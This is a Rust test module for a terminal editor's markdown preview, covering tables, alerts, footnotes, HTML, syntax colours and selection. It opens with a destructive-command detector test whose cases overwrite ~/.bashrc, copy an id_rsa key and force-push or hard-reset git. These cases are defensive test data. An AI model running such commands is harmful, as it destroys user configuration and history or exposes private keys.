            "echo don't > ~/.bashrc",
            "echo \\\" > ~/.bashrc",
            "echo \"unterminated > ~/.bashrc",
            "printf '%s\\\\' > ~/.bashrc",
            "cat payload >| ~/.profile",
            "echo \"hello\nworld # note\" > /tmp/x",
            // Fail-open: a quote left open makes the rescan read `#` as text.
            "echo don't # > ~/.bashrc",
            // A `\` continuation JOINS the lines, so the `#` opening the
            // next physical line is mid-word and not a comment.
            "echo a\\\n#x > /tmp/y",
            // `>&` is bash/zsh synonym for `&>` (truncates file).
            "echo '' >& ~/.bashrc",
            "cp id_rsa >& /tmp/out",
            // Digits must run to a word boundary: `>&2x` writes `./2x`.
            "echo overwritten >&2x",
            "echo x >&12ab",
            // Only a SINGLE `>` may precede a dup: zsh reads `>>&2` as file `./2`.
            "echo appended >>&2",
            "echo \" # > /tmp/y",
            "echo a=#x > /tmp/y",
            "echo a-#x > /tmp/y",
            "git push --force",
            "git reset --hard HEAD~3",
        ] {
            assert!(looks_destructive(bad), "{bad:?} should be flagged");
        }
        for ok in [
            "cargo build --release",
            "ls -la | grep foo",
            "curl https://example.com/api | jq .",
            "rm build.log",
            "echo hello",
            "python3 -m http.server",
            "cargo test 2>&1 | tail",
            "echo a >&2",
            "exec 2>&-",
            "echo a >&2 && echo done",
            "echo a >&2; echo done",
            "make >/dev/null",
            "echo a -> b",
            "ls # see https://x -> y",
            "echo '> quoted' # not a redirect",
            "echo \"a > b\"",
            "make >/dev/null 2>&1",
            "echo hi # writes > nothing\necho done",
            // A space before backslash ends the word, so `#` opens a comment.
            "echo a \\\n#x > /tmp/y",
            "echo a|#x > /tmp/y",
            "echo a;#x > /tmp/y",
            "echo a &#x > /tmp/y",
            "echo a)#x > /tmp/y",
            "echo \"open\necho x > ~/.bashrc\nmore\"",
            "if [ 3 -gt 2 ]; then echo yes; fi",
        ] {
            assert!(!looks_destructive(ok), "{ok:?} is ordinary");
        }
    }

    /// The colour the preview gives `word` on the code line containing
    /// `line` in a fence tagged `info`; `None` when it is not its own span
    /// or carries no colour of its own.
    fn fence_keyword_colour(info: &str, line: &str, word: &str) -> Option<Color> {
        let lines = render(&format!("```{info}\n{line}\n```"));
        let code_line = lines.iter().find(|l| text_of(l).contains(line))?;
        code_line
            .spans
            .iter()
            .find(|s| s.content.as_ref().trim() == word)?
            .style
            .fg
    }

    /// Fence info parsing resolves language aliases, rustdoc/mdBook comma
    /// attributes, and Pandoc braces, and rejects unknown or bare-attribute tags (#1642).
    #[test]
    fn lang_for_fence_resolves_names_and_attributes_and_rejects_unknown() {
        assert_eq!(lang_for_fence("codeql"), Some(LangKind::Ql));
        assert_eq!(lang_for_fence("ql"), Some(LangKind::Ql));
        for info in [
            "rust,ignore",
            "rust,no_run",
            "rust,should_panic",
            "Rust,editable",
        ] {
            assert_eq!(lang_for_fence(info), Some(LangKind::Rust), "{info}");
        }
        for info in [
            "{python}",
            "{.python}",
            "{.python .numberLines}",
            "{python echo=false}",
            "{#example .python .numberLines}",
            "{ #example .python }",
            "{.python #example}",
            "python,linenos",
        ] {
            assert_eq!(lang_for_fence(info), Some(LangKind::Python), "{info}");
        }
        assert_eq!(lang_for_fence("{r, echo=FALSE}"), lang_for_fence("r"));
        for info in [
            "",
            "text",
            "text,ignore",
            "{}",
            "{.}",
            "{#example}",
            "{#example linenos=true}",
            ",rust",
            "nosuchlang,rust",
        ] {
            assert_eq!(lang_for_fence(info), None, "{info:?}");
        }
    }

    /// Fenced code blocks apply tree-sitter keyword colours for bare languages
    /// and attribute-bearing tags, while unknown languages stay uncoloured (#1642).
    #[test]
    fn fenced_code_blocks_apply_tree_sitter_colours_with_or_without_attributes() {
        let rust = fence_keyword_colour("rust", "fn main() {}", "fn");
        assert_eq!(
            rust,
            Some(Color::Rgb(0xB4, 0x8E, 0xAD)),
            "fenced rust block carries the editor's keyword colour"
        );
        for info in ["rust,ignore", "rust,no_run"] {
            assert_eq!(
                fence_keyword_colour(info, "fn main() {}", "fn"),
                rust,
                "{info}"
            );
        }
        let python = fence_keyword_colour("python", "def f(): return 1", "def");
        assert!(python.is_some(), "a plain python fence is coloured");
        for info in ["{python}", "{.python .numberLines}"] {
            assert_eq!(
                fence_keyword_colour(info, "def f(): return 1", "def"),
                python,
                "{info}"
            );
        }
        assert_eq!(
            fence_keyword_colour("text,ignore", "fn main() {}", "fn"),
            None
        );
    }

    #[test]
    fn code_block_text_follows_the_theme_palette_not_base16() {
        // A fence in a language the highlighter doesn't know (and any gap the
        // highlighter leaves) must paint the ACTIVE theme's code foreground.
        let theme = *crate::theme::Theme::all()
            .iter()
            .find(|t| t.syntax().fg != crate::theme::SyntaxPalette::BASE16.fg)
            .expect("a bundled theme with a non-Base16 code palette");
        let (r, g, b) = theme.syntax().fg;
        let lines = render_markdown(
            "```notalanguage\nplain code line\n```\n",
            theme,
            &mut LangRegistry::new(),
        );
        let code = lines
            .iter()
            .flat_map(|l| l.spans.iter())
            .find(|s| s.content.as_ref() == "plain code line")
            .expect("the code line must render");
        assert_eq!(
            code.style.fg,
            Some(Color::Rgb(r, g, b)),
            "unhighlighted code must wear the theme's code fg, not Base16 slate"
        );
    }

    /// GitHub alerts draw coloured title rows and bars (including around nested
    /// code, tables, and runnable fences), while plain quotes and unknown
    /// `[!KIND]` markers stay muted italic blockquotes (#1386).
    #[test]
    fn github_alerts_render_coloured_bars_and_preserve_plain_quotes() {
        let lines = render("> [!WARNING]\n> text");
        let rows: Vec<String> = lines.iter().map(text_of).collect();
        assert_eq!(rows, ["\u{258e} \u{ea6c} Warning", "\u{258e} text"]);
        // One cell per glyph: the icon must not push the title right.
        assert_eq!(cells(&rows[0]), 11);
        let warning = Theme::default().ui(Color::Rgb(0xcc, 0xa7, 0x00));
        for line in &lines {
            assert_eq!(line.spans[0].style.fg, Some(warning), "bar of {line:?}");
        }
        let title = lines[0].spans[1].style;
        assert_eq!(title.fg, Some(warning));
        assert!(title.add_modifier.contains(Modifier::BOLD));
        assert!(
            !lines[1].spans[1]
                .style
                .add_modifier
                .contains(Modifier::ITALIC)
        );

        for (marker, label) in [
            ("NOTE", "Note"),
            ("TIP", "Tip"),
            ("IMPORTANT", "Important"),
            ("CAUTION", "Caution"),
        ] {
            let rows: Vec<String> = render(&format!("> [!{marker}]\n> body"))
                .iter()
                .map(text_of)
                .collect();
            assert!(rows[0].ends_with(&format!(" {label}")), "{rows:?}");
            assert_eq!(rows[1..], ["\u{258e} body"], "{marker}");
        }

        // Plain quotes and unknown alert kinds stay dim italic blockquotes.
        for (md, row) in [
            ("> quoted wisdom", "\u{258e} quoted wisdom"),
            ("> [!UNKNOWN]\n> text", "\u{258e} [!UNKNOWN] text"),
        ] {
            let lines = render(md);
            let rows: Vec<String> = lines.iter().map(text_of).collect();
            assert_eq!(rows, [row]);
            assert_eq!(lines[0].spans[0].style.fg, Some(Theme::default().ui(DIM)));
            assert!(
                lines[0].spans[1]
                    .style
                    .add_modifier
                    .contains(Modifier::ITALIC),
                "{md:?}"
            );
        }

        // Code blocks, tables, and runnable fences inside alerts keep the bar / play glyph.
        let nested = render(
            "> [!WARNING]\n> ```rust\n> let x = 1;\n> ```\n>\n> | a | b |\n> | - | - |\n> | 1 | 2 |",
        );
        let nested_rows: Vec<String> = nested.iter().map(text_of).collect();
        let row = |needle: &str| {
            nested
                .iter()
                .find(|l| text_of(l).contains(needle))
                .unwrap_or_else(|| panic!("{needle:?} in {nested_rows:?}"))
        };
        assert_eq!(text_of(row("let x = 1;")), "\u{258e} \u{258e} let x = 1;");
        for needle in [
            "let x = 1;",
            "a \u{2502} b",
            "\u{2500}\u{253c}\u{2500}",
            "1 \u{2502} 2",
        ] {
            assert_eq!(row(needle).spans[0].style.fg, Some(warning), "{needle:?}");
        }
        let run = render("> [!TIP]\n> ```sh\n> make dev\n> ```");
        let first = run
            .iter()
            .find(|l| text_of(l).contains("make dev"))
            .expect("code row");
        assert_eq!(first.spans[0].content.as_ref(), RUN_GLYPH, "{first:?}");
        assert_eq!(text_of(first), format!("{RUN_GLYPH}\u{258e} make dev"));
    }

    /// Markdown tables pad columns to the widest cell by screen width (CJK wide
    /// glyphs and combining marks), honour left/right/centre alignment without
    /// leaking to subsequent tables, and pad short rows (#861).
    #[test]
    fn table_alignment_cell_width_and_missing_cell_padding() {
        let basic = all_text(&render(
            "| name | value |\n| --- | --- |\n| a | long-value |\n| bbbb | c |",
        ));
        assert!(basic.contains("name \u{2502} value"), "got:\n{basic}");
        assert!(basic.contains("a    \u{2502} long-value"), "got:\n{basic}");
        assert!(basic.contains("\u{2500}\u{253c}\u{2500}"), "got:\n{basic}");

        // Left, right, centre, and default delimiter alignment.
        let aligned: Vec<String> = render(
            "| item | amount | note | kind |\n\
             | :--- | ---: | :---: | --- |\n\
             | rent | 1200 | due | x |\n\
             | tea | 5 | ok, paid | yy |",
        )
        .iter()
        .map(text_of)
        .collect();
        let row = |first: &str| {
            aligned
                .iter()
                .find(|r| r.starts_with(first))
                .unwrap_or_else(|| panic!("no row starting {first:?} in {aligned:#?}"))
                .clone()
        };
        assert_eq!(
            row("item"),
            "item \u{2502} amount \u{2502}   note   \u{2502} kind"
        );
        assert_eq!(
            row("rent"),
            "rent \u{2502}   1200 \u{2502}   due    \u{2502} x   "
        );
        assert_eq!(
            row("tea"),
            "tea  \u{2502}      5 \u{2502} ok, paid \u{2502} yy  "
        );

        // Wide CJK cells align seams and row widths by screen cells.
        let wide_right =
            render("| category | amount |\n| --- | ---: |\n| 食費 (food) | 300 |\n| rent | 1200 |");
        let seams: Vec<(String, usize)> = wide_right
            .iter()
            .map(text_of)
            .filter_map(|t| {
                let at = t.find(['\u{2502}', '\u{253c}'])?;
                Some((t.clone(), cells(&t[..at])))
            })
            .collect();
        assert_eq!(seams.len(), 4, "header, rule and two rows: {seams:#?}");
        assert!(
            seams.iter().all(|(_, col)| *col == seams[0].1),
            "{seams:#?}"
        );
        let widths: Vec<usize> = seams.iter().map(|(t, _)| cells(t)).collect();
        assert!(widths.iter().all(|w| *w == widths[0]), "{seams:#?}");

        let pipe_rows = |md: &str| -> Vec<String> {
            render(md)
                .iter()
                .map(text_of)
                .filter(|t| t.contains('\u{2502}'))
                .collect()
        };
        assert_eq!(
            pipe_rows(
                "| category | amount |\n| --- | --- |\n| 食費 (food) | 300 |\n| rent | 1200 |"
            ),
            [
                "category    \u{2502} amount",
                "食費 (food) \u{2502} 300   ",
                "rent        \u{2502} 1200  ",
            ]
        );
        // Combining accent takes zero extra cells.
        assert_eq!(
            pipe_rows("| name | n |\n| --- | --- |\n| cafe\u{301} | 1 |\n| tea | 2 |"),
            [
                "name \u{2502} n",
                "cafe\u{301} \u{2502} 1",
                "tea  \u{2502} 2"
            ]
        );
        // Short row leaves aligned blank padding.
        assert_eq!(
            pipe_rows("| a | b |\n| --- | ---: |\n| x |\n| yy | 12 |"),
            ["a  \u{2502}  b", "x  \u{2502}   ", "yy \u{2502} 12"]
        );

        // Alignment does not leak from one table into the next.
        let two_tables: Vec<String> =
            render("| n |\n| ---: |\n| 1 |\n| 100 |\n\ntext\n\n| m |\n| --- |\n| 1 |\n| 100 |")
                .iter()
                .map(text_of)
                .collect();
        let ones: Vec<&String> = two_tables.iter().filter(|r| r.trim() == "1").collect();
        assert_eq!(ones, ["  1", "1  "], "{two_tables:#?}");
    }

    /// #1056: wide tables fit the preview width by shrinking the widest
    /// columns first, wrapping cell text inside its own column with aligned
    /// `│` seams, drawing the header rule at the fitted width, preserving
    /// inline styles/links inside cells, and clipping with `…` if even
    /// minimum column widths exceed the pane.
    #[test]
    fn wide_table_wraps_inside_cells_and_keeps_seams_aligned() {
        let md = "\
| Requirement | Why |
| --- | --- |
| A fairly long first column cell that sets the column width | A second column with enough words to run past the right edge of the preview pane |
| **Rust** 1.85+ and `cargo` | Builds the binary and runs the [test suite](docs/TEST.md) across platforms |
";
        let mut reg = LangRegistry::new();
        let (lines, _, _, _, links, has_tables) = render_markdown_mapped_at_width(
            md,
            Theme::default(),
            &mut reg,
            None,
            BlockOutputs::new(),
            Some(80),
        );
        assert!(has_tables);
        let table_rows: Vec<&Line<'static>> = lines
            .iter()
            .filter(|l| {
                let t = text_of(l);
                t.contains('\u{2502}') || t.contains('\u{253c}')
            })
            .collect();
        assert!(
            table_rows.len() > 4,
            "prose cells must wrap into multiple table rows: {table_rows:#?}"
        );
        let seam_col = |t: &str| {
            let at = t
                .find(['\u{2502}', '\u{253c}'])
                .expect("every table line has a seam");
            cells(&t[..at])
        };
        let expected_seam = seam_col(&text_of(table_rows[0]));
        for row in &table_rows {
            let t = text_of(row);
            assert!(
                cells(&t) <= 80,
                "row exceeded 80 cells ({}): {t:?}",
                cells(&t)
            );
            assert_eq!(
                seam_col(&t),
                expected_seam,
                "every row seam must line up at col {expected_seam}: {t:?}"
            );
        }
        // Only one header rule line (`┼`) at the fitted width.
        let rules: Vec<String> = table_rows
            .iter()
            .map(|l| text_of(l))
            .filter(|t| t.contains('\u{253c}'))
            .collect();
        assert_eq!(rules.len(), 1, "single header separator rule: {rules:#?}");
        // Inline styles and links survive inside cells.
        let bold_rust = lines.iter().flat_map(|l| l.spans.iter()).find(|s| {
            s.content.as_ref() == "Rust" && s.style.add_modifier.contains(Modifier::BOLD)
        });
        assert!(bold_rust.is_some(), "bold span preserved in table cell");
        let code_cargo = lines.iter().flat_map(|l| l.spans.iter()).find(|s| {
            s.content.as_ref() == "cargo" && s.style.fg == Some(Theme::default().ui(CODE))
        });
        assert!(code_cargo.is_some(), "code span preserved in table cell");
        assert_eq!(links.links.len(), 1, "link in table cell recorded");
        assert_eq!(links.links[0].dest, "docs/TEST.md");
        assert!(!links.links[0].spans.is_empty());

        // Narrow columns keep their natural width when a single prose column
        // can absorb the shrink (4-column table at 104 cells).
        let four_col = "\
| # | Topic | Question it answers | File |
| --- | --- | --- | --- |
| 01 | Soil | What is in the soil (sand, clay, silt, organic matter, water, air)? Which parts change by season and which stay fixed? | `01-soil.md` |
| 02 | **Weather** | For each month, how much rain falls, how warm is it, and how does that change what we can plant? | `02-weather.md` |
";
        let fitted = render_markdown_to_width(four_col, Theme::default(), &mut reg, 104);
        let fitted_rows: Vec<String> = fitted
            .iter()
            .map(text_of)
            .filter(|t| t.contains('\u{2502}') || t.contains('\u{253c}'))
            .collect();
        assert!(
            fitted_rows.iter().all(|r| cells(r) <= 104),
            "4-column table must fit 104 cells: {fitted_rows:#?}"
        );
        assert!(
            fitted_rows.iter().any(|r| r.contains("02-weather.md")),
            "short File column must stay intact while prose wraps: {fitted_rows:#?}"
        );

        // When even minimum widths exceed the pane, rows clip cleanly with `…`.
        let many_cols = "\
| ColumnOne | ColumnTwo | ColumnThree | ColumnFour | ColumnFive | ColumnSix |
| --- | --- | --- | --- | --- | --- |
| value-one | value-two | value-three | value-four | value-five | value-six |
";
        let clipped = render_markdown_to_width(many_cols, Theme::default(), &mut reg, 30);
        let clipped_rows: Vec<String> = clipped
            .iter()
            .map(text_of)
            .filter(|t| !t.is_empty())
            .collect();
        assert!(
            clipped_rows
                .iter()
                .all(|r| cells(r) <= 30 && r.ends_with('\u{2026}')),
            "oversized multi-column table must clip every row at 30 cells with …: {clipped_rows:#?}"
        );
    }

    /// Leading YAML and TOML front matter is hidden without shifting source-map
    /// lines, while later `---` rules and setext headings still render (#1385).
    #[test]
    fn front_matter_is_hidden_while_later_rules_and_setext_headings_render() {
        let rule = "\u{2500}".repeat(RULE_COLS);
        let md = "---\ntitle: Release notes\ndate: 2026-10-01\ntags: [a, b]\n---\n\n\
                  Body text.\n\n## What's new\n";
        let mut reg = LangRegistry::new();
        let (lines, _, _, map, _) =
            render_markdown_mapped(md, Theme::default(), &mut reg, None, BlockOutputs::new());
        let text = all_text(&lines);
        assert_eq!(text_of(&lines[0]), "Body text.", "{text}");
        assert!(text.contains("What's new"), "{text}");
        for absent in ["title", "2026-10-01", "tags", rule.as_str()] {
            assert!(!text.contains(absent), "{absent:?} rendered: {text}");
        }
        assert_eq!(built_line_for_source(&map, 6), Some(0), "{map:?}");

        let toml = all_text(&render(
            "+++\ntitle = \"Hugo\"\ndraft = false\n+++\n\nBody.\n",
        ));
        assert_eq!(toml.trim(), "Body.");

        // Later `---` renders as a rule, and text over `---` stays a setext heading.
        let later = all_text(&render("Intro\n\n---\n\nkey: value\n---\n\nAfter\n"));
        assert!(later.contains(&rule), "{later}");
        assert!(later.contains("key: value") && later.contains("After"));
        let setext = render("Intro\n\nSetext\n---\n");
        let heading = setext
            .iter()
            .flat_map(|l| l.spans.iter())
            .find(|s| s.content.as_ref() == "Setext")
            .expect("the setext heading renders");
        assert!(heading.style.add_modifier.contains(Modifier::BOLD));
    }

    /// #970: GFM footnotes render references as numbered `[1]` badges in
    /// reference order and collect definitions into a bottom "Footnotes" block
    /// with followable links intact.
    #[test]
    fn gfm_footnotes_render_numbered_refs_and_bottom_section() {
        let md = "\
Intro with a footnote[^a] and a second[^b].

[^b]: Second note with [docs](https://example.com).

Body continues.

[^a]: First footnote text.
";
        let mut reg = LangRegistry::new();
        let (lines, _, _, _, links) =
            render_markdown_mapped(md, Theme::BLACK, &mut reg, None, BlockOutputs::new());
        let text = all_text(&lines);
        assert!(text.contains("footnote[1]"), "{text}");
        assert!(text.contains("second[2]"), "{text}");
        assert!(!text.contains("[^a]") && !text.contains("[^b]"), "{text}");
        let body_pos = text.find("Body continues.").expect("body");
        let heading_pos = text.find("Footnotes").expect("Footnotes heading");
        let first_pos = text.find("1. First footnote text.").expect("first def");
        let second_pos = text.find("2. Second note with docs.").expect("second def");
        assert!(
            body_pos < heading_pos && heading_pos < first_pos && first_pos < second_pos,
            "definitions must appear under Footnotes at the bottom in reference order: {text}"
        );
        // Link inside footnote definition keeps valid line/span coordinates.
        assert_eq!(links.links.len(), 1);
        assert_eq!(links.links[0].dest, "https://example.com");
        let (line_idx, span_idx) = links.links[0].spans[0];
        assert_eq!(lines[line_idx].spans[span_idx].content.as_ref(), "docs");
    }

    #[test]
    fn footnote_links_and_fences_keep_their_source_and_final_rows() {
        let md = "See[^One] twice[^one].\n\n[^ONE]: [inside](a.md)\n\n    ```sh\n    echo hello\n    ```\n\n[after](b.md)\n\n[^unused]: - example\n";
        let (lines, _, runs, map, links) = render_markdown_mapped(
            md,
            Theme::BLACK,
            &mut LangRegistry::new(),
            None,
            BlockOutputs::new(),
        );
        let text = all_text(&lines);
        assert!(text.contains("See[1] twice[1]"), "{text}");
        assert!(text.contains("2.") && text.contains("example"), "{text}");
        assert_eq!(links.links[0].dest, "b.md");
        assert_eq!(links.links[1].dest, "a.md");
        let (row, span) = links.links[1].spans[0];
        assert_eq!(lines[row].spans[span].content, "inside");
        assert_eq!(runs[0].lines, (4, 7));
        assert!(text_of(&lines[runs[0].first_line]).contains("echo hello"));
        assert!(map.windows(2).all(|w| w[0].0 < w[1].0 && w[0].1 <= w[1].1));
    }

    #[test]
    fn html_blocks_decode_entities_and_keep_comments_and_script_contents_hidden() {
        let md = "<details>\n<summary>A &amp; B</summary>\n<!-- a\ncomment -->\n<img alt='A &copy; B' src=assets/test.svg>\n<a href=\"guide.md?a=1&amp;b=2\">jump</a>\n</details>\n\nHi <script>hide()</script><style>.gone {}</style>there";
        let (lines, _, _, _, links) = render_markdown_mapped(
            md,
            Theme::BLACK,
            &mut LangRegistry::new(),
            None,
            BlockOutputs::new(),
        );
        let text = all_text(&lines);
        assert!(
            text.contains("A & B") && text.contains("A © B (assets/test.svg)"),
            "{text}"
        );
        assert!(text.contains("Hi there"), "{text}");
        assert!(
            !text.contains("comment") && !text.contains("hide") && !text.contains("gone"),
            "{text}"
        );
        assert_eq!(links.links[0].dest, "guide.md?a=1&b=2");
        let (row, span) = links.links[0].spans[0];
        assert_eq!(lines[row].spans[span].content, "jump");
    }

    /// #970: raw HTML blocks (`<details>`, `<summary>`, `<hr>`, `<img>`) and
    /// inline HTML (`<kbd>`, `<br>`, `<sub>`, `<a>`) render their text instead
    /// of vanishing, while comments and `<script>` stay hidden.
    #[test]
    fn html_blocks_and_inline_html_render_readable_text() {
        let md = "\
<!-- hidden comment -->

<details><summary>Click</summary>hidden html</details>

Press <kbd>Ctrl</kbd>+<kbd>S</kbd><br>H<sub>2</sub>O and <img src=\"logo.png\" alt=\"Logo\"> &amp; <a href=\"https://example.org\">site</a>.

<script>alert('x')</script>
";
        let mut reg = LangRegistry::new();
        let (lines, _, _, _, links) =
            render_markdown_mapped(md, Theme::BLACK, &mut reg, None, BlockOutputs::new());
        let text = all_text(&lines);
        assert!(text.contains("\u{25b8} Click"), "summary rendered: {text}");
        assert!(
            text.contains("hidden html"),
            "details body rendered: {text}"
        );
        assert!(text.contains("Press Ctrl+S"), "kbd text kept: {text}");
        assert!(text.contains("H2O"), "sub text kept: {text}");
        assert!(
            text.contains("\u{f03e} Logo (logo.png)"),
            "img alt+src rendered: {text}"
        );
        assert!(text.contains("& site."), "entities decoded: {text}");
        assert!(!text.contains("hidden comment"), "comments hidden: {text}");
        assert!(!text.contains("alert"), "script hidden: {text}");
        // `<br>` broke the line between `Press Ctrl+S` and `H2O`.
        let kbd_row = lines
            .iter()
            .position(|l| text_of(l).contains("Press Ctrl+S"))
            .unwrap();
        let sub_row = lines
            .iter()
            .position(|l| text_of(l).contains("H2O"))
            .unwrap();
        assert!(sub_row > kbd_row, "<br> must split the line: {lines:#?}");
        // `<kbd>` text uses the code colour, and `<a href>` is followable.
        let ctrl_span = lines[kbd_row]
            .spans
            .iter()
            .find(|s| s.content.as_ref() == "Ctrl")
            .unwrap();
        assert_eq!(ctrl_span.style.fg, Some(Theme::BLACK.ui(CODE)));
        assert_eq!(links.links.len(), 1);
        assert_eq!(links.links[0].dest, "https://example.org");
    }

    #[test]
    fn html_pre_blocks_preserve_line_breaks_indentation_and_filter_controls() {
        let md = "\
<pre>mkdir build
cd build
cmake ..</pre>

<pre>
  if ok:
\treturn 1

  return 0\x1b[31m\x07
</pre>

After pre.
";
        let mut reg = LangRegistry::new();
        let (lines, _, _, _, _) =
            render_markdown_mapped(md, Theme::BLACK, &mut reg, None, BlockOutputs::new());
        let rows: Vec<String> = lines.iter().map(text_of).collect();
        let mkdir_idx = rows.iter().position(|r| r == "mkdir build").expect("mkdir");
        assert_eq!(rows[mkdir_idx + 1], "cd build");
        assert_eq!(rows[mkdir_idx + 2], "cmake ..");

        let if_idx = rows.iter().position(|r| r == "  if ok:").expect("indented");
        assert_eq!(rows[if_idx + 1], "    return 1");
        assert_eq!(rows[if_idx + 2], "");
        assert_eq!(rows[if_idx + 3], "  return 0 [31m ");
        assert!(
            rows.iter()
                .all(|r| !r.contains('\x1b') && !r.contains('\x07')),
            "unsafe terminal controls must stay filtered: {rows:#?}"
        );
        assert_eq!(
            lines[mkdir_idx].spans[0].style.fg,
            Some(Theme::BLACK.ui(CODE))
        );
        let after_idx = rows
            .iter()
            .position(|r| r == "After pre.")
            .expect("paragraph after pre");
        assert_eq!(
            lines[after_idx].spans[0].style.fg,
            Some(Theme::BLACK.ui(FG))
        );
    }
}

#[cfg(test)]
mod preview_selection_tests {
    use super::*;

    fn preview(rows: &[&str]) -> MarkdownPreview {
        MarkdownPreview {
            lines: Vec::new(),
            scroll: 0,
            built_seq: 0,
            images: Vec::new(),
            anchor_rows: Vec::new(),
            runnables: Vec::new(),
            run_rows: Vec::new(),
            wrap_key: (0, 0),
            last_area: ratatui::layout::Rect::default(),
            rows: rows
                .iter()
                .map(|r| r.chars().map(|c| c.to_string()).collect())
                .collect(),
            selection: None,
            dragging: false,
            notebook: false,
            notebook_cells: Vec::new(),
            notebook_selected: 0,
            notebook_editing: None,
            notebook_pending_d: false,
            notebook_pending_reveal: None,
            doc_path: None,
            program: None,
            media: false,
            source_map: Vec::new(),
            row_of_line: Vec::new(),
            scroll_to_source: None,
            links: MdLinks::default(),
            follows: None,
            built_width: None,
            has_tables: false,
            table_source: None,
            built_inline_images: true,
        }
    }

    /// Preview selection copies single/multi-row drags regardless of direction,
    /// ignores zero-area clicks, keeps wide-glyph columns aligned, marks exact
    /// dragged cells, and clamps past rendered rows (#215).
    #[test]
    fn selection_extracts_and_marks_cells_across_rows_wide_glyphs_and_bounds() {
        let mut p = preview(&["Hello world", "second line", "third line"]);
        p.selection = Some(((0, 0), (0, 4)));
        assert_eq!(p.selection_text(), "Hello");
        p.selection = Some(((0, 6), (2, 4)));
        assert_eq!(p.selection_text(), "world\nsecond line\nthird");
        // Upward drag selects the same span.
        p.selection = Some(((2, 4), (0, 6)));
        assert_eq!(p.selection_text(), "world\nsecond line\nthird");
        p.selection = None;
        assert_eq!(p.selection_text(), "");
        assert!(!p.has_selection());

        // Zero-area click is a caret, not a selection.
        let mut p = preview(&["abcdef", "ghijkl"]);
        p.selection = Some(((0, 3), (0, 3)));
        assert!(!p.has_selection());
        assert!(!p.cell_selected(0, 3));
        assert_eq!(p.selection_text(), "");

        // `cell_selected` marks exact dragged bounds across rows.
        p.selection = Some(((0, 2), (1, 1)));
        assert!(!p.cell_selected(0, 1), "before anchor");
        assert!(p.cell_selected(0, 2), "anchor cell");
        assert!(p.cell_selected(0, 5), "end of first row");
        assert!(p.cell_selected(1, 0), "start of head row");
        assert!(p.cell_selected(1, 1), "head cell");
        assert!(!p.cell_selected(1, 2), "past head");
        assert!(!p.cell_selected(2, 0), "below selection");

        // Wide glyphs keep screen-column indexing aligned.
        let mut wide = preview(&[""]);
        wide.rows = vec![vec![
            "\u{5e83}".to_string(),
            String::new(),
            "a".to_string(),
            "b".to_string(),
        ]];
        wide.selection = Some(((0, 0), (0, 2)));
        assert_eq!(wide.selection_text(), "\u{5e83}a");
        wide.selection = Some(((0, 2), (0, 3)));
        assert_eq!(wide.selection_text(), "ab");

        // Selection extending past rendered rows is harmless.
        let mut short = preview(&["only row"]);
        short.selection = Some(((0, 2), (9, 40)));
        assert_eq!(short.selection_text(), "ly row");
    }

    /// #931: a link keeps its destination and is hit exactly on the cells
    /// that paint it, wrapped and scrolled; headings slug as GitHub's do.
    #[test]
    fn links_hit_where_they_paint_and_headings_slug_like_github() {
        let md =
            "# Usage notes\n\nSee [the setup guide](docs/SETUP.md) and [](x).\n\n## Usage notes!\n";
        let mut reg = LangRegistry::new();
        let (lines, _, _, _, links) =
            render_markdown_mapped(md, Theme::BLACK, &mut reg, None, BlockOutputs::new());
        assert_eq!(
            links.links.len(),
            1,
            "an empty link draws nothing to follow"
        );
        assert_eq!(links.links[0].dest, "docs/SETUP.md");
        let slugs = [
            ("usage-notes".to_string(), 0),
            ("usage-notes-1".to_string(), 4),
        ];
        assert_eq!(links.headings, slugs);
        let mut p = preview(&[]);
        p.last_area = Rect::new(0, 0, 12, 8);
        let mut row = 0;
        for l in &lines {
            p.row_of_line.push(row);
            row += Paragraph::new(l.clone())
                .wrap(Wrap { trim: false })
                .line_count(12)
                .max(1);
        }
        (p.lines, p.links) = (lines, links);
        for scroll in [0, 2] {
            p.scroll = scroll;
            let mut buf = Buffer::empty(p.last_area);
            let para = Paragraph::new(p.lines.clone()).wrap(Wrap { trim: false });
            para.scroll((scroll, 0)).render(p.last_area, &mut buf);
            let hits: Vec<(u16, u16)> = (0..8)
                .flat_map(|y| (0..12).map(move |x| (x, y)))
                .filter(|&(x, y)| p.link_at(x, y) == Some(0))
                .collect();
            let text: String = hits.iter().map(|&c| buf[c].symbol()).collect();
            assert_eq!(text.split_whitespace().collect::<String>(), "thesetupguide");
            assert!(hits.last().unwrap().1 > hits[0].1, "the link wraps");
        }
        assert!(p.scroll_to_heading("Usage-Notes-1"));
        assert_eq!(p.scroll_to_source, Some(4));
        assert!(!p.scroll_to_heading("nope"));
    }
}
